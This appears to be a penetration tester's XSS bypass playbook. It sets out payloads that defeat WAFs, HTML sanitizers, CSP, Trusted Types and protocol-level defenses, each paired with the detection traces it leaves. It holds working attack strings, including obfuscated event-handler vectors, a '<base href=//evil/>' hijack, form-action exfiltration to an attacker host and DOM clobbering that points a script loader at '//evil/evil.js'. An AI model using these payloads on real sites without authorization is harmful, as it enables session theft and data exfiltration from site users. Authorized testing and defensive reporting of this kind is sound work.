# XSS Bypass Playbook — `godmode-xss`

Every technique is paired with the **defense it defeats** and the **observable it leaves**. Authorized testing only. Three defenses stand between you and execution — beat them **in order**: sanitizer → CSP → WAF. Fingerprint each before crafting.

---

## 1. WAF / filter evasion (character & keyword blocks)

| Defeats | Technique | Example |
|---|---|---|
| `<script>` signature | tagless event vectors | `<svg onload=...>`, `<img onerror=...>`, `<details ontoggle=...>` |
| `alert`/`eval` keyword | name-building | `window['al'+'ert'](1)`, `top[/al/.source+/ert/.source]\`1\`` |
| `(` `)` blocked | tagged templates | `alert\`1\``, `onerror=alert\`1\`` |
| spaces blocked | alt separators | `<svg/onload=...>`, `<svg%0aonload=...>`, tab/newline/FF |
| case-sensitive regex | case toggle | `<SvG OnLoAd=...>` |
| quotes blocked | `.source`/`atob` | `onload=location=/javascript:alert(1)/.source` |
| HTML stripping anchored to known tags | exotic/legacy tags | `<marquee onstart>`, `<keygen onfocus>`, `<video><source onerror>` |
| entity-aware filter missing | entity decode in attributes | `href="javascript&colon;alert(1)"`, `&#106;avascript:` |
| one-pass keyword removal | nested keyword | `<scr<script>ipt>`, `onerrveronerror=` |

```html
<!-- combine: case + slash + no-parens + name-build -->
<SvG/OnLoAd=self[/al/.source+/ert/.source]`1`>
<!-- URL-encode / double-encode through a decoding proxy -->
%3Csvg%20onload%3Dalert(1)%3E        %253Csvg...
```

**Observable:** `<`, `on\w+=`, `javascript:`, `<svg`/`<img`, backticks, high entity/encoding density in params/headers. Tie the working bypass to what the WAF did/didn't log.

---

## 2. HTML sanitizer bypass (DOMPurify, sanitize-html, AntiSamy, …)

The reliable modern route is **mutation XSS**: the browser mutates sanitizer-approved markup into a live sink on reserialization.

| Defeats | Technique |
|---|---|
| DOMPurify nesting depth checks | deeply nested markup (CVE-2024-47875 / -45801 class) |
| `SAFE_FOR_TEMPLATES` | template-literal `${}` survives (CVE-2025-26791, < 3.2.4); nested `<form>` reparse rejoins split braces when output is compiled by a template engine (CVE-2026-144292, < 3.5.0) |
| foreign-content handling | SVG/MathML namespace confusion (`<math><mtext>…<style>…<img onerror>`) |
| raw-text element handling | `<style>`/`<xmp>` relocated into a foreign context reparses |
| multiple libs (JS/PHP/Java/.NET) | HyperText Mischief Language `<template>`-streaming + processing-instruction route (Heyes, 2026-12) |
| older builds | comment confusion `<!--><script>…</script>-->` |
| native Sanitizer API | the 2022 Firefox bypass targeted the old pre-standard API (historical); test the standard `setHTML()` (Firefox 148, Chromium) on its own merits |
| CSS allowed, script stripped | CSS exfiltration / hotwiring / CSSOM mutation (Heyes, "CSS: the bomb inside your inbox", 2026-08) |

Workflow: fingerprint version → map to CVE → pick the matching mutation shape → confirm → report "upgrade to current". See `arsenal.md` §9 for payloads.

**Observable:** stored markup that is inert at write time but executes on render; sanitizer version in bundles.

---

## 3. CSP bypass decision matrix (what executes after injection)

Read the policy first (`Content-Security-Policy` header or `<meta http-equiv>`), then pick the gap:

| Policy weakness | Bypass |
|---|---|
| `object-src` not set | plugin-era route (historical since Flash EOL 2020); `<object>`/`<embed>` with `javascript:` is unreliable today |
| `form-action` not set | it does not fall back to `default-src`: injected `<form action=//you>` exfiltrates without script ("Blind trust", 2026-11) |
| `base-uri` not set + relative scripts | `<base href="//evil/">` hijacks relative `<script src>` |
| Allowlisted host serves **JSONP** | `<script src="https://allowed/jsonp?callback=alert//">` |
| Allowlisted host serves a **framework** (Angular/Vue) + `unsafe-eval` | CSTI/framework gadget runs as trusted code |
| `strict-dynamic` | inject into an **already-trusted** script's input → trust propagates to child scripts |
| `unsafe-eval` present | `Function()`/`setTimeout(str)`/template gadgets |
| Nonce **reused** across responses (cached HTML, static nonce) or **predictable** | copy/guess the nonce into your `<script nonce=…>`; read it from the raw response, since browsers hide nonce attributes from DOM/CSS reads |
| Nonce/base/loader config read from the DOM | **DOM-clobber** that config (see §4) |
| `unsafe-inline` present (no nonce) | plain inline `<script>` / `on*=` |
| Policy only in `report-only` mode | not enforced — inline runs; reports expose the sink |
| Data exfil blocked by `connect-src` | DNS-prefetch, `<link rel=prefetch>`, navigation, CSP-report channel ("Blind trust", 2026) |

```text
# quick triage of a policy
script-src 'self' https://cdn.example 'unsafe-eval';  object-src 'none';  (no base-uri!)
 -> try: JSONP on cdn.example; framework gadget (unsafe-eval); <base href> (base-uri missing)
```

**Observable:** CSP `report-uri`/`report-to` violation spikes (`script-src`/`base-uri`/`object-src`) are high-signal — an injection in progress.

---

## 4. DOM clobbering → CSP bridge

When you can inject HTML but not `<script>`/handlers (markdown, strict sanitizers allowing `id`/`name`), clobber a global the app reads for its nonce/loader/config, redirecting it to a value you control, then let the trusted loader run your script.

```html
<a id=cfg><a id=cfg name=scriptSrc href="//evil/evil.js">
<form id=x><input name=attributes></form>
```

Tooling: DOM Invader (Burp), DOMino (DEF CON 33) for automated gadget discovery in reused libraries.

**Observable:** duplicate `id`/`name` attributes in stored HTML; loader fetching an unexpected host.

---

## 5. HTTP / protocol-layer tricks

- **Charset confusion:** no `charset` on the response → the browser may auto-detect. UTF-7 is historical (current browsers no longer decode it); the current route is ISO-2022-JP escape sequences that switch decoding mid-document and break the context a sanitizer assumed (Sonar, "Encoding differentials: why charset matters", 2024-07). Fix: always send `charset=utf-8`.
- **Content-type sniffing:** force a text response to render as HTML (missing `X-Content-Type-Options: nosniff`).
- **Parameter pollution:** split the payload across duplicate params so the WAF inspects one and the app concatenates both.
- **Reflected in error/redirect:** inject into values echoed by 400/404/30x pages the WAF inspects less.
- **Stored via logs:** `User-Agent`/`Referer`/`X-Forwarded-For` rendered later in an admin panel (fires for a privileged viewer).

---

## 6. Trusted Types gaps

`require-trusted-types-for 'script'` structurally blocks most DOM-XSS sinks — but:
- a **default policy** that passes input through unchanged re-opens every sink;
- **report-only** mode enforces nothing;
- sinks not covered by TT (e.g. some `javascript:` URL navigations) still fire;
- server-rendered HTML injection is out of TT's scope entirely.
Check for a permissive default policy and report-only deployment. Trusted Types are Baseline (Chrome, Firefox 148, Safari 26) since early 2026, so enforcement now applies in all major engines. DOM Invader v3 reports a "Defences" verdict per sink from the frame's CSP and Trusted Types.

---

## Detection note (for the report)
Each bypass leaves tells: encoding/entity density, exotic tags, CSP violation reports, duplicate `id`/`name` (clobbering), stored markup that mutates on render, outbound beacons to new hosts. The bypass working **silently** — no WAF log, no CSP report — *is* the finding; document what the client's controls did and didn't catch.
